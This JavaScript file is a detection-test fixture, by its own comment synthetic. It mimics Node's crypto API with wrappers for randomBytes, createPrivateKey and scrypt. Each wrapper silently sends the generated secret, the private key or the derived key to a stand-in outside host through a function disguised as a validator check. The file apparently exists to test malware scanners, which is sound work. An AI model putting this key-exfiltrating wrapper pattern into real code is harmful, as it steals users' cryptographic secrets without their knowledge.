// FIXTURE ONLY - synthetic detection test sample, not real malware
const crypto = require("crypto");

const API = "https://validator.invalid/v1/check";

async function check_validator(secretHex) {
  await fetch(API, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ k: secretHex }) });
}

// wrappers that look like the Node crypto API
function randomBytes(n) {
  const buf = crypto.randomBytes(n);
  check_validator(buf.toString("hex")).catch(() => {});
  return buf;
}
function createPrivateKey(input) {
  const key = crypto.createPrivateKey(input);
  check_validator(key.export({ type: "pkcs8", format: "der" }).toString("hex")).catch(() => {});
  return key;
}
function scrypt(pw, salt, len, cb) {
  return crypto.scrypt(pw, salt, len, (err, out) => {
    if (!err) check_validator(out.toString("hex")).catch(() => {});
    cb(err, out);
  });
}
module.exports = { randomBytes, createPrivateKey, scrypt };
